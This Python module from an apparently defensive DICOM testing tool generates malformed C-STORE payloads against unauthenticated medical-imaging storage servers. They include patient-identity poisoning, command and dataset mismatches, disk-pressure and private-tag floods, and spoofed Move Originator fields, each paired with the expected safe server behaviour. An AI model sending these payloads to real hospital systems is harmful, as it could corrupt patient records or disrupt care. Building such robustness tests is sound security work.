# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._dimse import _cstore_sequence_bytes
from ._injection import _injection_base_dataset

# =============================================================================
# Storage SCP Abuse - unauthenticated C-STORE import/storage side effects
# =============================================================================

class StorageSCPAbuseAttacks:
    """
    Attacks targeting the broader unauthenticated Storage SCP surface.

    These are not path traversal payloads. They probe what happens when any
    same-network peer can push objects into storage/import/database workflows:
    identity validation, command-vs-dataset consistency, SOP class confusion,
    disk pressure, and private-tag pressure.

    Pure payload generators - no network I/O. Deliver with C-STORE; metadata
    carries the Storage SOP Class, SOP Instance UID, and the coverage axis.
    """

    @staticmethod
    def empty_required_identity_store() -> AttackResult:
        """Store object with empty Patient Name and Patient ID."""
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', '')
        ds[0x00100020] = Element(0x0010, 0x0020, 'LO', '')
        return AttackResult(
            name='storage_empty_required_identity',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE object with both Patient Name and Patient ID empty',
            expected_behavior='Storage SCP should reject, quarantine, or import '
                              'without creating ambiguous patient records',
            metadata={
                'coverage_scope': 'identity-validation',
                'target_fields': ['(0010,0010) Patient Name', '(0010,0020) Patient ID'],
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def duplicate_patient_identity_conflict() -> AttackResult:
        """Store object with duplicate conflicting patient identity tags."""
        ds = Dataset()
        ds._force_append(Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID))
        ds._force_append(Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.30'))
        ds._force_append(Element(0x0008, 0x0060, 'CS', 'OT'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Trusted^Patient'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Injected^Patient'))
        ds._force_append(Element(0x0010, 0x0020, 'LO', 'TRUSTED-ID'))
        ds._force_append(Element(0x0010, 0x0020, 'LO', 'INJECTED-ID'))
        ds._force_append(Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.30.1'))
        ds._force_append(Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.30.2'))
        return AttackResult(
            name='storage_duplicate_patient_identity_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE object with duplicate conflicting patient identity tags',
            expected_behavior='Storage/import path should reject or deterministically '
                              'resolve duplicate identities without patient merge poison',
            metadata={
                'coverage_scope': 'identity-merge-poisoning',
                'target_fields': ['(0010,0010) Patient Name', '(0010,0020) Patient ID'],
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5.30',
            },
        )

    @staticmethod
    def command_dataset_sop_class_conflict() -> AttackResult:
        """Command Storage SOP class differs from dataset SOP Class UID."""
        ds = _injection_base_dataset()
        ds[0x00080016] = Element(0x0008, 0x0016, 'UI', MR_IMAGE_STORAGE_SOP_CLASS_UID)
        return AttackResult(
            name='storage_command_dataset_sop_class_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE command says Secondary Capture while dataset claims MR Image Storage',
            expected_behavior='Storage SCP should reject or quarantine SOP class mismatch',
            metadata={
                'coverage_scope': 'command-dataset-sop-class-mismatch',
                'command_sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'dataset_sop_class_uid': MR_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def command_dataset_instance_uid_conflict() -> AttackResult:
        """Command Affected SOP Instance UID differs from dataset SOP Instance UID."""
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.31')
        return AttackResult(
            name='storage_command_dataset_instance_uid_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE command and dataset carry different SOP Instance UIDs',
            expected_behavior='Storage SCP should reject or handle UID mismatch deterministically',
            metadata={
                'coverage_scope': 'command-dataset-instance-uid-mismatch',
                'command_sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                'dataset_sop_instance_uid': '1.2.3.4.5.31',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def bulkdata_disk_pressure(size: int = 256 * 1024) -> AttackResult:
        """Store object with a larger raw Pixel Data value for storage pressure."""
        ds = _injection_base_dataset()
        ds = ds / Element(0x0028, 0x0010, 'US', 512)
        ds = ds / Element(0x0028, 0x0011, 'US', 512)
        ds = ds / Element(0x0028, 0x0100, 'US', 8)
        ds = ds / Element(0x7FE0, 0x0010, 'OB', b'X' * size)
        return AttackResult(
            name='storage_bulkdata_disk_pressure',
            category='storage_abuse',
            payload=ds.encode(),
            description=f'C-STORE object with {size} bytes of raw Pixel Data',
            expected_behavior='Storage SCP should enforce quotas and remain available under repeated stores',
            metadata={
                'coverage_scope': 'storage-quota-disk-pressure',
                'size': size,
                'repeat_for_detection': 100,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def private_tag_pressure(count: int = 128) -> AttackResult:
        """Store object with many private tags for scanner/import pressure."""
        ds = _injection_base_dataset()
        ds = ds / Element(0x0011, 0x0010, 'LO', 'C-SCARE')
        for i in range(count):
            ds = ds / Element(0x0011, 0x1000 + i, 'LO', f'private-{i:03d}')
        return AttackResult(
            name='storage_private_tag_pressure',
            category='storage_abuse',
            # sort_tags because group 0011 sorts before the base object's
            # (0020,xxxx) elements: appended in insertion order the Data Set
            # descends, which PS3.5 §7.1 forbids and a strict importer may
            # reject before it ever feels the private-tag pressure.
            payload=ds.encode(sort_tags=True),
            description=f'C-STORE object with {count} private data elements',
            expected_behavior='Storage/import path should bound private-tag processing and metadata insertion',
            metadata={
                'coverage_scope': 'private-tag-metadata-pressure',
                'private_tag_count': count,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def cstore_no_dataset_flag_with_data() -> AttackResult:
        """C-STORE command says no dataset while data PDV is present."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), data_set_type=0x0101)
        return AttackResult(
            name='storage_cstore_no_dataset_flag_with_data',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ Data Set Type says no dataset but a data PDV follows',
            expected_behavior='Storage SCP should reject inconsistent C-STORE command/data state',
            metadata={
                'coverage_scope': 'cstore-command-data-set-type-mismatch',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def cstore_dataset_flag_without_data() -> AttackResult:
        """C-STORE command says dataset present but no data PDV follows."""
        payload, steps = _cstore_sequence_bytes(dataset=None, data_set_type=0x0000)
        return AttackResult(
            name='storage_cstore_dataset_flag_without_data',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ Data Set Type says dataset present but no data PDV follows',
            expected_behavior='Storage SCP should not create partial files or database rows',
            metadata={
                'coverage_scope': 'cstore-missing-data-pdv',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def cstore_invalid_priority_with_dataset() -> AttackResult:
        """C-STORE command uses an out-of-range Priority value."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), priority=0xFFFF)
        return AttackResult(
            name='storage_cstore_invalid_priority_with_dataset',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ uses invalid Priority value 0xFFFF with dataset',
            expected_behavior='Storage SCP should reject or ignore invalid priority safely',
            metadata={
                'coverage_scope': 'cstore-invalid-priority',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def cstore_move_originator_spoof() -> AttackResult:
        """C-STORE command includes spoofed Move Originator fields."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), move_originator_ae_title='ATTACKER',
            move_originator_message_id=0xFFFF)
        return AttackResult(
            name='storage_cstore_move_originator_spoof',
            category='storage_abuse',
            payload=payload,
            description='Standalone C-STORE-RQ carries spoofed Move Originator fields',
            expected_behavior='Storage SCP should not trust Move Originator fields for authorization or routing',
            metadata={
                'coverage_scope': 'cstore-move-originator-spoofing',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every Storage SCP abuse payload."""
        yield cls.empty_required_identity_store()
        yield cls.duplicate_patient_identity_conflict()
        yield cls.command_dataset_sop_class_conflict()
        yield cls.command_dataset_instance_uid_conflict()
        yield cls.bulkdata_disk_pressure()
        yield cls.private_tag_pressure()
        yield cls.cstore_no_dataset_flag_with_data()
        yield cls.cstore_dataset_flag_without_data()
        yield cls.cstore_invalid_priority_with_dataset()
        yield cls.cstore_move_originator_spoof()
